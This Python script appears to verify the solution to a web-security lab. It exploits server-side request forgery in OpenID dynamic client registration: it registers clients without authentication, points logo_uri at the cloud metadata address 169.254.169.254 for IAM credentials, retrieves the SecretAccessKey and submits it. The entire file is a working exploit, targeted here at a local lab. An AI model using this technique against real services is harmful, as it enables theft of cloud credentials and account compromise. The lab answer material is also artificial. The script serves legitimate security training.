#!/usr/bin/env python3
"""
Verify: SSRF via OpenID dynamic client registration.

Mirrors the official solution:
  1. GET /.well-known/openid-configuration → registration_endpoint is /reg.
  2. POST /reg with redirect_uris → client registered WITHOUT authentication,
     response contains client_id.
  3. GET /client/<client_id>/logo → the OAuth service fetches the client's
     logo_uri SERVER-SIDE (an arbitrary URL) and returns it.
  4. Re-register with logo_uri = http://169.254.169.254/latest/meta-data/iam/
     security-credentials/admin/ → the logo endpoint now returns the cloud
     metadata, including the SecretAccessKey.
  5. Submit the stolen key to /submit-solution → solved.
"""
import json
import urllib.parse
import urllib.request

BASE = "http://127.0.0.1:4100"
OAUTH = "oauth.lvh.me:4100"
BLOG = "blog.lvh.me:4100"


def http(method, host, path, body=None, headers=None):
    url = f"{BASE}{path}"
    if isinstance(body, dict):
        data = json.dumps(body).encode()
    elif isinstance(body, str):
        data = body.encode()
    else:
        data = body  # already bytes or None
    req = urllib.request.Request(url, data=data, method=method)
    req.add_header("Host", host)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    if data is not None and not any(h.lower() == "content-type" for h in req.headers):
        req.add_header("Content-Type", "application/json" if isinstance(body, dict)
                       else "application/x-www-form-urlencoded")
    with urllib.request.urlopen(req, timeout=8) as r:
        return r.status, r.read().decode("utf-8", "replace")


def main():
    # 1) OIDC discovery
    st, body = http("GET", OAUTH, "/.well-known/openid-configuration")
    cfg = json.loads(body)
    print(f"[1] discovery -> {st}, registration_endpoint = {cfg['registration_endpoint']}")

    # 2) dynamic registration (no auth)
    st, body = http("POST", OAUTH, "/reg",
                    body={"redirect_uris": ["https://example.com"]})
    client1 = json.loads(body)
    print(f"[2] POST /reg (redirect_uris only) -> {st}, client_id = {client1['client_id']}")

    # 3) confirm the logo endpoint fetches logo_uri server-side
    st, body = http("POST", OAUTH, "/reg",
                    body={"redirect_uris": ["https://example.com"],
                          "logo_uri": f"http://{BLOG}/"})   # any URL → OOB probe
    client2 = json.loads(body)
    print(f"[3] POST /reg with logo_uri -> {st}, client_id = {client2['client_id']}")
    st, body = http("GET", OAUTH, f"/client/{client2['client_id']}/logo")
    print(f"    GET /client/.../logo -> {st} (server fetched logo_uri: {'Blog' in body})")

    # 4) SSRF to the cloud metadata endpoint
    target = "http://169.254.169.254/latest/meta-data/iam/security-credentials/admin/"
    st, body = http("POST", OAUTH, "/reg",
                    body={"redirect_uris": ["https://example.com"],
                          "logo_uri": target})
    client3 = json.loads(body)
    print(f"[4] POST /reg logo_uri=169.254.169.254... -> {st}, client_id = {client3['client_id']}")
    st, body = http("GET", OAUTH, f"/client/{client3['client_id']}/logo")
    metadata = json.loads(body)
    key = metadata.get("SecretAccessKey")
    print(f"    GET /client/.../logo -> {st}")
    print(f"    stolen SecretAccessKey = {key}")

    # 5) submit the key
    data = urllib.parse.urlencode({"answer": key}).encode()
    st, body = http("POST", BLOG, "/submit-solution", data)
    print(f"[5] POST /submit-solution -> {st}: solved = {'Congratulations' in body}")

    ok = (cfg.get("registration_endpoint")
          and client1.get("client_id")
          and key
          and "Congratulations" in body)
    print("\nRESULT:", "SOLVED" if ok else "RETRY")


if __name__ == "__main__":
    main()